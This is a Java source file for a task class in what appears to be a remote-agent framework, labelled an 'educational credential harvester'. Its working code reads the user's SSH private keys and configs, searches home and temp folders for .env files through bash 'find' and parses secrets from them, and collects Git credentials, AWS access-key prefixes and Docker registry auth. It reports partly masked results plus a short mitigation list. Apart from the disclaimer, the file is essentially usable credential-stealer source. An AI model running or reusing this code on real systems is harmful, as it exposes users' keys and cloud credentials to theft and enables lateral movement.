package lab.javelin.agent.tasks;

import com.fasterxml.jackson.databind.JsonNode;

import java.io.BufferedReader;
import java.io.File;
import java.io.FileReader;
import java.io.InputStreamReader;
import java.nio.file.Files;
import java.nio.file.Path;
import java.nio.file.Paths;
import java.util.ArrayList;
import java.util.List;
import java.util.regex.Matcher;
import java.util.regex.Pattern;
import java.util.logging.Logger;

/**
 * Educational credential harvester demonstrating systematic sensitive data collection techniques.
 * Shows how malware can steal SSH keys, API tokens, cloud credentials, and configuration files.
 *
 * <p>This task demonstrates comprehensive credential harvesting methods used by advanced malware:
 * <ul>
 *   <li>SSH private key extraction and encryption analysis</li>
 *   <li>Environment file parsing for API keys and secrets</li>
 *   <li>Git configuration analysis for repository access</li>
 *   <li>AWS credentials and configuration harvesting</li>
 *   <li>Docker secrets and registry authentication theft</li>
 * </ul>
 *
 * <p><strong>Attack Vectors Demonstrated:</strong>
 * <ul>
 *   <li>File system enumeration for credential stores</li>
 *   <li>Configuration file parsing and secret extraction</li>
 *   <li>SSH key analysis for lateral movement opportunities</li>
 *   <li>Cloud service credential theft for infrastructure access</li>
 * </ul>
 *
 * <p><strong>EDUCATIONAL PURPOSE ONLY</strong> - Demonstrates credential theft techniques
 * for cybersecurity awareness and defensive training.
 *
 * @author Javelin Educational Framework
 * @version 1.0
 * @since 2026-05-03
 */
public class CredentialTask implements TaskRunner {
    private static final Logger log = Logger.getLogger(CredentialTask.class.getName());

    /**
     * Executes credential harvesting operations based on specified target type.
     *
     * @param params JSON parameters containing action: "ssh", "env", "git", "aws", "docker", or "all"
     * @return String comprehensive report of found credentials and security recommendations
     * @throws Exception if file access fails or credential parsing encounters errors
     */
    public String execute(JsonNode params) throws Exception {
        String action = params.has("action") ? params.get("action").asText() : "all";

        return switch (action.toLowerCase()) {
            case "ssh" -> harvestSSHKeys();
            case "env" -> harvestEnvFiles();
            case "git" -> harvestGitConfigs();
            case "aws" -> harvestAWSCredentials();
            case "docker" -> harvestDockerSecrets();
            case "all" -> harvestAllCredentials();
            default -> "Available actions: ssh, env, git, aws, docker, all";
        };
    }

    private String harvestAllCredentials() {
        StringBuilder result = new StringBuilder();
        result.append("🎯 COMPLETE CREDENTIAL HARVEST\n");
        result.append("══════════════════════════════════════════════════\n\n");

        result.append(harvestSSHKeys()).append("\n");
        result.append(harvestEnvFiles()).append("\n");
        result.append(harvestGitConfigs()).append("\n");
        result.append(harvestAWSCredentials()).append("\n");
        result.append(harvestDockerSecrets()).append("\n");

        result.append("🚨 CREDENTIAL SECURITY SUMMARY:\n");
        result.append("═══════════════════════════════════════\n");
        result.append("⚠️  Found sensitive data that could provide:\n");
        result.append("   • Remote server access (SSH)\n");
        result.append("   • API access tokens\n");
        result.append("   • Cloud service credentials\n");
        result.append("   • Database connection strings\n");
        result.append("   • Container registry access\n\n");
        result.append("🛡️  MITIGATION: Use key managers, rotate credentials,\n");
        result.append("    restrict file permissions, monitor access logs\n");

        return result.toString();
    }

    /**
     * Harvests SSH private keys from user's .ssh directory for lateral movement analysis.
     *
     * <p>This method demonstrates how malware discovers and analyzes SSH authentication material:
     * <ul>
     *   <li>Enumerates common SSH key types (RSA, Ed25519, ECDSA, DSA)</li>
     *   <li>Analyzes key encryption status (encrypted vs plaintext)</li>
     *   <li>Extracts public key fingerprints for target identification</li>
     *   <li>Reads SSH client configuration for target discovery</li>
     *   <li>Analyzes known_hosts for network reconnaissance</li>
     * </ul>
     *
     * <p><strong>Security Impact:</strong> Unencrypted SSH private keys provide immediate
     * lateral movement capabilities. Even encrypted keys may be vulnerable to dictionary
     * attacks or can be used if the attacker obtains the passphrase through other means.
     *
     * <p><strong>Detection Opportunities:</strong>
     * <ul>
     *   <li>Monitor .ssh directory access patterns</li>
     *   <li>Alert on bulk SSH key file reads</li>
     *   <li>Log SSH authentication attempts from compromised keys</li>
     * </ul>
     *
     * @return String detailed analysis of SSH authentication infrastructure and security posture
     */
    private String harvestSSHKeys() {
        StringBuilder result = new StringBuilder();
        result.append("🔑 SSH KEY HARVESTING\n");
        result.append("═══════════════════════════════════════\n");

        String homeDir = System.getProperty("user.home");
        String sshDir = homeDir + "/.ssh";

        File sshFolder = new File(sshDir);
        if (!sshFolder.exists()) {
            result.append("❌ No SSH directory found\n");
            return result.toString();
        }

        result.append("📁 SSH directory found: ").append(sshDir).append("\n");

        // Common SSH key files
        String[] keyFiles = {"id_rsa", "id_ed25519", "id_ecdsa", "id_dsa"};
        String[] configFiles = {"config", "known_hosts", "authorized_keys"};

        for (String keyFile : keyFiles) {
            File privateKey = new File(sshDir, keyFile);
            File publicKey = new File(sshDir, keyFile + ".pub");

            if (privateKey.exists()) {
                result.append("🔐 PRIVATE KEY: ").append(keyFile).append(" (")
                      .append(privateKey.length()).append(" bytes)\n");

                try {
                    String content = Files.readString(privateKey.toPath());
                    if (content.contains("ENCRYPTED")) {
                        result.append("   🔒 Key is encrypted (password protected)\n");
                    } else {
                        result.append("   🚨 UNENCRYPTED PRIVATE KEY - HIGH RISK!\n");
                    }

                    // Extract key type
                    if (content.contains("BEGIN OPENSSH PRIVATE KEY")) {
                        result.append("   📋 Type: OpenSSH format\n");
                    } else if (content.contains("BEGIN RSA PRIVATE KEY")) {
                        result.append("   📋 Type: RSA PEM format\n");
                    }

                } catch (Exception e) {
                    result.append("   ❌ Cannot read key: ").append(e.getMessage()).append("\n");
                }
            }

            if (publicKey.exists()) {
                result.append("🔓 PUBLIC KEY: ").append(keyFile).append(".pub\n");
                try {
                    String content = Files.readString(publicKey.toPath());
                    String[] parts = content.trim().split(" ");
                    if (parts.length >= 3) {
                        result.append("   📧 Associated email/comment: ").append(parts[2]).append("\n");
                    }
                } catch (Exception e) {
                    result.append("   ❌ Cannot read public key\n");
                }
            }
        }

        // SSH config analysis
        for (String configFile : configFiles) {
            File config = new File(sshDir, configFile);
            if (config.exists()) {
                result.append("⚙️  CONFIG: ").append(configFile).append(" (")
                      .append(config.length()).append(" bytes)\n");

                if (configFile.equals("config")) {
                    analyzeSSHConfig(config, result);
                } else if (configFile.equals("known_hosts")) {
                    result.append("   🌐 Contains ").append(countLines(config))
                          .append(" known host entries\n");
                }
            }
        }

        return result.toString();
    }

    private void analyzeSSHConfig(File configFile, StringBuilder result) {
        try (BufferedReader reader = new BufferedReader(new FileReader(configFile))) {
            String line;
            int hosts = 0;
            List<String> hostnames = new ArrayList<>();

            while ((line = reader.readLine()) != null) {
                line = line.trim();
                if (line.startsWith("Host ") && !line.contains("*")) {
                    hosts++;
                    String hostname = line.substring(5).trim();
                    if (hostnames.size() < 5) {
                        hostnames.add(hostname);
                    }
                }
            }

            result.append("   🖥️  ").append(hosts).append(" configured hosts\n");
            for (String hostname : hostnames) {
                result.append("      • ").append(hostname).append("\n");
            }
            if (hosts > 5) {
                result.append("      • ... and ").append(hosts - 5).append(" more\n");
            }

        } catch (Exception e) {
            result.append("   ❌ Config analysis failed\n");
        }
    }

    private String harvestEnvFiles() {
        StringBuilder result = new StringBuilder();
        result.append("🌍 ENVIRONMENT FILE HARVESTING\n");
        result.append("═══════════════════════════════════════\n");

        String homeDir = System.getProperty("user.home");
        List<String> searchPaths = List.of(
            homeDir,
            homeDir + "/Desktop",
            homeDir + "/Documents",
            homeDir + "/Projects",
            "/tmp",
            "/var/tmp"
        );

        Pattern secretPattern = Pattern.compile(
            "(password|passwd|pwd|token|key|secret|api|auth)\\s*[=:]\\s*['\"]?([^\\s'\"]+)",
            Pattern.CASE_INSENSITIVE
        );

        int envFilesFound = 0;
        int secretsFound = 0;

        for (String searchPath : searchPaths) {
            try {
                String command = "find \"" + searchPath + "\" -maxdepth 3 -name \".env*\" -type f 2>/dev/null";
                String output = executeCommand(command);

                if (!output.trim().isEmpty()) {
                    String[] envFiles = output.trim().split("\n");
                    for (String envFile : envFiles) {
                        if (!envFile.trim().isEmpty()) {
                            envFilesFound++;
                            result.append("📄 ENV FILE: ").append(envFile).append("\n");

                            File file = new File(envFile);
                            if (file.length() < 50000) { // Only read small files
                                try (BufferedReader reader = new BufferedReader(new FileReader(file))) {
                                    String line;
                                    int lineNum = 0;
                                    while ((line = reader.readLine()) != null && lineNum < 50) {
                                        lineNum++;
                                        Matcher matcher = secretPattern.matcher(line);
                                        if (matcher.find()) {
                                            secretsFound++;
                                            String key = matcher.group(1);
                                            String value = matcher.group(2);
                                            // Mask the value for security
                                            String maskedValue = value.length() > 4 ?
                                                value.substring(0, 4) + "*".repeat(value.length() - 4) :
                                                "*".repeat(value.length());

                                            result.append("   🔑 Line ").append(lineNum)
                                                  .append(": ").append(key).append("=").append(maskedValue).append("\n");
                                        }
                                    }
                                } catch (Exception e) {
                                    result.append("   ❌ Cannot read file: ").append(e.getMessage()).append("\n");
                                }
                            } else {
                                result.append("   📏 File too large (").append(file.length()).append(" bytes)\n");
                            }
                        }
                    }
                }
            } catch (Exception e) {
                // Continue searching other paths
            }
        }

        result.append("\n📊 SUMMARY:\n");
        result.append("   📄 Environment files found: ").append(envFilesFound).append("\n");
        result.append("   🔑 Potential secrets found: ").append(secretsFound).append("\n");

        if (secretsFound > 0) {
            result.append("   🚨 HIGH RISK: Plaintext credentials detected!\n");
        }

        return result.toString();
    }

    private String harvestGitConfigs() {
        StringBuilder result = new StringBuilder();
        result.append("🐙 GIT CREDENTIAL HARVESTING\n");
        result.append("═══════════════════════════════════════\n");

        String homeDir = System.getProperty("user.home");

        // Global git config
        File globalConfig = new File(homeDir, ".gitconfig");
        if (globalConfig.exists()) {
            result.append("⚙️  Global git config found\n");
            try {
                String content = Files.readString(globalConfig.toPath());
                extractGitCredentials(content, result, "global");
            } catch (Exception e) {
                result.append("   ❌ Cannot read global config\n");
            }
        }

        // Git credentials file
        File credentialsFile = new File(homeDir, ".git-credentials");
        if (credentialsFile.exists()) {
            result.append("🔑 Git credentials file found\n");
            try {
                String content = Files.readString(credentialsFile.toPath());
                String[] lines = content.split("\n");
                for (String line : lines) {
                    if (line.contains("://")) {
                        // Mask credentials in URLs
                        String masked = line.replaceAll("://([^:]+):([^@]+)@", "://$1:****@");
                        result.append("   🌐 ").append(masked).append("\n");
                    }
                }
            } catch (Exception e) {
                result.append("   ❌ Cannot read credentials file\n");
            }
        }

        // Search for git repos with configs
        try {
            String command = "find \"" + homeDir + "\" -name \".git\" -type d -maxdepth 4 2>/dev/null | head -10";
            String output = executeCommand(command);

            if (!output.trim().isEmpty()) {
                result.append("\n📁 Git repositories found:\n");
                String[] repos = output.trim().split("\n");
                for (String repo : repos) {
                    if (!repo.trim().isEmpty()) {
                        result.append("   📂 ").append(repo.replace("/.git", "")).append("\n");

                        // Check repo config
                        File repoConfig = new File(repo, "config");
                        if (repoConfig.exists()) {
                            try {
                                String content = Files.readString(repoConfig.toPath());
                                if (content.contains("[remote") || content.contains("url =")) {
                                    result.append("      🔗 Has remote configuration\n");
                                }
                            } catch (Exception e) {
                                // Continue
                            }
                        }
                    }
                }
            }
        } catch (Exception e) {
            result.append("Repository search failed\n");
        }

        return result.toString();
    }

    private void extractGitCredentials(String content, StringBuilder result, String source) {
        String[] lines = content.split("\n");
        for (String line : lines) {
            line = line.trim();
            if (line.contains("email =")) {
                result.append("   📧 Email: ").append(line.substring(line.indexOf("=") + 1).trim()).append("\n");
            } else if (line.contains("name =")) {
                result.append("   👤 Name: ").append(line.substring(line.indexOf("=") + 1).trim()).append("\n");
            } else if (line.contains("token =")) {
                String token = line.substring(line.indexOf("=") + 1).trim();
                result.append("   🔑 Token: ").append(token.substring(0, Math.min(8, token.length()))).append("****\n");
            }
        }
    }

    private String harvestAWSCredentials() {
        StringBuilder result = new StringBuilder();
        result.append("☁️  AWS CREDENTIAL HARVESTING\n");
        result.append("═══════════════════════════════════════\n");

        String homeDir = System.getProperty("user.home");
        String awsDir = homeDir + "/.aws";

        File awsFolder = new File(awsDir);
        if (!awsFolder.exists()) {
            result.append("❌ No AWS directory found\n");
            return result.toString();
        }

        result.append("📁 AWS directory found: ").append(awsDir).append("\n");

        // AWS credentials file
        File credentialsFile = new File(awsDir, "credentials");
        if (credentialsFile.exists()) {
            result.append("🔑 AWS credentials file found\n");
            try {
                String content = Files.readString(credentialsFile.toPath());
                String[] lines = content.split("\n");
                String currentProfile = "default";

                for (String line : lines) {
                    line = line.trim();
                    if (line.startsWith("[") && line.endsWith("]")) {
                        currentProfile = line.substring(1, line.length() - 1);
                        result.append("   👤 Profile: ").append(currentProfile).append("\n");
                    } else if (line.startsWith("aws_access_key_id")) {
                        String key = line.substring(line.indexOf("=") + 1).trim();
                        result.append("      🔑 Access Key: ").append(key.substring(0, Math.min(8, key.length()))).append("****\n");
                    } else if (line.startsWith("aws_secret_access_key")) {
                        result.append("      🔐 Secret Key: ****hidden****\n");
                    } else if (line.startsWith("region")) {
                        result.append("      🌍 Region: ").append(line.substring(line.indexOf("=") + 1).trim()).append("\n");
                    }
                }
            } catch (Exception e) {
                result.append("   ❌ Cannot read credentials\n");
            }
        }

        // AWS config file
        File configFile = new File(awsDir, "config");
        if (configFile.exists()) {
            result.append("⚙️  AWS config file found\n");
        }

        return result.toString();
    }

    private String harvestDockerSecrets() {
        StringBuilder result = new StringBuilder();
        result.append("🐳 DOCKER SECRET HARVESTING\n");
        result.append("═══════════════════════════════════════\n");

        String homeDir = System.getProperty("user.home");

        // Docker config
        File dockerConfig = new File(homeDir + "/.docker/config.json");
        if (dockerConfig.exists()) {
            result.append("🔧 Docker config found\n");
            try {
                String content = Files.readString(dockerConfig.toPath());
                if (content.contains("auths")) {
                    result.append("   🔑 Registry authentications found\n");
                    // Extract registry URLs (without credentials)
                    Pattern registryPattern = Pattern.compile("\"(https?://[^\"]+)\"");
                    Matcher matcher = registryPattern.matcher(content);
                    while (matcher.find()) {
                        result.append("      🌐 Registry: ").append(matcher.group(1)).append("\n");
                    }
                }
            } catch (Exception e) {
                result.append("   ❌ Cannot read config\n");
            }
        } else {
            result.append("❌ No Docker config found\n");
        }

        return result.toString();
    }

    private String executeCommand(String command) throws Exception {
        ProcessBuilder pb = new ProcessBuilder("/bin/bash", "-c", command);
        Process process = pb.start();

        StringBuilder output = new StringBuilder();
        try (BufferedReader reader = new BufferedReader(
                new InputStreamReader(process.getInputStream()))) {
            String line;
            while ((line = reader.readLine()) != null) {
                output.append(line).append("\n");
            }
        }

        process.waitFor();
        return output.toString();
    }

    private int countLines(File file) {
        try {
            return (int) Files.lines(file.toPath()).count();
        } catch (Exception e) {
            return 0;
        }
    }
}